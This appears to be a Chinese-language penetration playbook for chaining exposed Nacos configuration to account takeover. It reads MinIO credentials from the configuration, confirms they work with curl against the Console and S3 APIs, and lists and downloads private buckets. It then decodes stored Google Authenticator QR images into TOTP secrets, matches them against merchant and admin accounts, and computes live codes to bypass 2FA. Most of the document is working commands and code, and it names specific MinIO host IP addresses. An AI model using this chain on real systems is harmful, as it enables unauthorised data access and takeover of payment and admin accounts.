# Nacos 明文 MinIO 凭据 → 私有桶读取 → TOTP 种子批量还原

## 0. 适用面与前置
- 目标为 Nacos 配置中心 + MinIO（S3 兼容）对象存储 + Spring Boot 支付/管理后台的组合。
- 已能以任一方式读到 Nacos 配置内容：未授权 `/nacos/v1/cs/configs`，或拿到 config_info 表 / 整库备份（本案例来自 `nacos.config_info`）。
- MinIO 8008(Console)/8009(S3 API) 或 9000/9001 公网可达。
- **全程只读**：只做 ListBuckets / ListObjectsV2 / GetObject / Console 登录；不 PUT、不 DELETE、不改 ACL、不建用户。

## 1. 取凭据（两种来源）
```bash
# a) Nacos HTTP（未开鉴权时）
curl -sS --noproxy '*' "http://<nacos>:8848/nacos/v1/cs/configs?dataId=minio.yml&group=<GROUP>"
#    也可先 /nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=100 枚举 dataId

# b) 已拿到库/备份时，直接按组枚举
#    SELECT group_id, data_id, content FROM nacos.config_info WHERE data_id LIKE '%minio%';
#    典型 group：<APP>-APP / <APP>-ORDER / <APP>-ADMIN
```
配置体常见字段：
```yaml
url: http://<minio-host>:8009
access-key: '<REDACTED>'      # 32+ 字符，可能含 / + =
secret-key: '<REDACTED>'
bucketName: dev-object
```

## 2. 凭据判活（两面各一发，缺一不可）
```bash
AK='<REDACTED>'; SK='<REDACTED>'
H='<minio-host>'

# 2.1 Console 认证面：204 即为有效凭据
curl -sS -o /dev/null -w '%{http_code}\n' -X POST \
  -H 'Content-Type: application/json' \
  -d "{\"accessKey\":\"$AK\",\"secretKey\":\"$SK\"}" \
  "http://$H:8008/api/v1/login"
# 期望 204；错误凭据为 401 {"message":"The Access Key Id you provided does not exist in our records."}

# 2.2 S3 面：ListAllMyBuckets
curl -sS --noproxy '*' --aws-sigv4 'aws:amz:us-east-1:s3' --user "$AK:$SK" \
  "http://$H:8009/" -o buckets.xml -w '%{http_code}\n'
grep -o '<Name>[^<]*' buckets.xml
# 期望 200 + <ListAllMyBucketsResult><Buckets>...
# 注意：AK 含 '/' 时 curl --user 会解析异常，直接改用 boto3（endpoint_url + aws_access_key_id/secret_access_key）最稳。
```

## 3. 列私有桶 + 匿名阴性对照（判「非预期读取」的关键）
```bash
B=data   # 逐个桶名替换；先 ListBuckets 拿到全量桶名
# 3.1 鉴权列桶
curl -sS --aws-sigv4 'aws:amz:us-east-1:s3' --user "$AK:$SK" \
  "http://$H:8009/$B?list-type=2&max-keys=1000" -o list_$B.xml -w '%{http_code}\n'
# 期望 200，<KeyCount>N</KeyCount>（IsTruncated=true 时带 continuation-token 翻页，脚本化用 boto3 paginator）

# 3.2 同 URL 去掉凭据
curl -sS --noproxy '*' "http://$H:8009/$B?list-type=2" -o anon_$B.xml -w '%{http_code}\n'
# 期望 403 <Code>AccessDenied</Code>
```
> 403/200 的对照成立，才写「非预期访问私有桶」；只有匿名也能列的部分另属「公开桶」结论。

## 4. 从桶里捞 2FA 种子
后台用户列表常把 GA 绑定二维码存成图片（字段名 quickBarcodeUrl / googleQr / otpQr）。
```bash
# 4.1 按前缀筛（key 通常含 admin/quickBarcode/ 或 user/barcode/）
curl -sS --aws-sigv4 'aws:amz:us-east-1:s3' --user "$AK:$SK" \
  "http://$H:8009/$B?list-type=2&prefix=admin/quickBarcode/&max-keys=1000" | grep -o '<Key>[^<]*'

# 4.2 批量下载 + 本地解码
cat > qr.py <<'PY'
import sys, cv2, glob
for f in glob.glob('dl/*.jpg') + glob.glob('dl/*.png'):
    d = cv2.QRCodeDetector(); s,_,_ = d.detectAndDecode(cv2.imread(f))
    if s.startswith('otpauth://'): print(f, s)
PY
python3 qr.py | tee qr_out.txt
# 输出形如 otpauth://totp/<issuer>:<user>?secret=<BASE32>&issuer=<issuer>
# 去重：grep -oE 'secret=[A-Z2-7]+' qr_out.txt | sort -u
```

## 5. 命中判定：是不是线上活账户
只有和业务库交叉命中才算「可用的 2FA 绕过面」，否则只是 dev 残留图片：
```sql
SELECT id, login_account, google_secret
FROM <pay_schema>.merchant_user_info
WHERE google_secret IN ('<解码出的 N 个 32 位 BASE32>');
-- 同法查 admin_user_info / user_info
```
命中即为线上商户/管理员的 TOTP 种子：口令已知（弱口令、库内加盐哈希离线还原、配置泄露）时可直接现算 6 位码通过 2FA。
```python
# TOTP 现算（RFC6238，注意 offset=digest[-1]&0x0f）
import hmac, hashlib, struct, base64, time
def totp(secret, t=None):
    key = base64.b32decode(secret + '=' * (-len(secret) % 8))
    c = int((t or time.time()) // 30)
    d = hmac.new(key, struct.pack('>Q', c), hashlib.sha1).digest()
    o = d[-1] & 0x0f
    return str((struct.unpack('>I', d[o:o+4])[0] & 0x7fffffff) % 10**6).zfill(6)
```

## 6. 判据汇总
| 环节 | 成立条件 | 常见假阳性 |
|---|---|---|
| 凭据来源 | 配置体里完整 AK/SK 对 | 只有 AK 或占位符、注释掉的旧值 |
| Console | POST /api/v1/login → 204 | 302 到登录页 / 401 文案 |
| S3 | ListBuckets → 200 `ListAllMyBucketsResult` | 200 但是 nginx/SPA 错误页（看 Content-Type 与 XML 根标签） |
| 私有桶 | 鉴权 200 + 匿名 403（同 URL） | 匿名也 200 → 属公开桶，另记 |
| 种子有效 | 与业务库 google_secret 有交集 | 全部只在 dev/测试库 → 仅信息泄露 |

## 7. 失败原因清单
- **走代理造成 000/403/502 假阴性**：MinIO 端口多为明文 HTTP，必须 `--noproxy '*'`。
- **curl --user 被 AK 里的 `/` 拆坏**：改用 boto3 或自行构造 Authorization 头。
- **误用另一实例的凭据**：同一运营方常有多套 MinIO（如 154.221.0.20:9000 与 34.96.162.216:8009），凭据互不通用；错误表现为 `InvalidAccessKeyId` 而非 `SignatureDoesNotMatch`——前者=AK 不属于该实例，后者=AK 存在但 SK 错。
- **只读不写**：不要用 `mc mb/rm/cp` 验证权限，避免破坏生产桶。
- **二维码非 TOTP**：有些 quickBarcode 是收款码/分享码，先看解码前缀是否 `otpauth://`。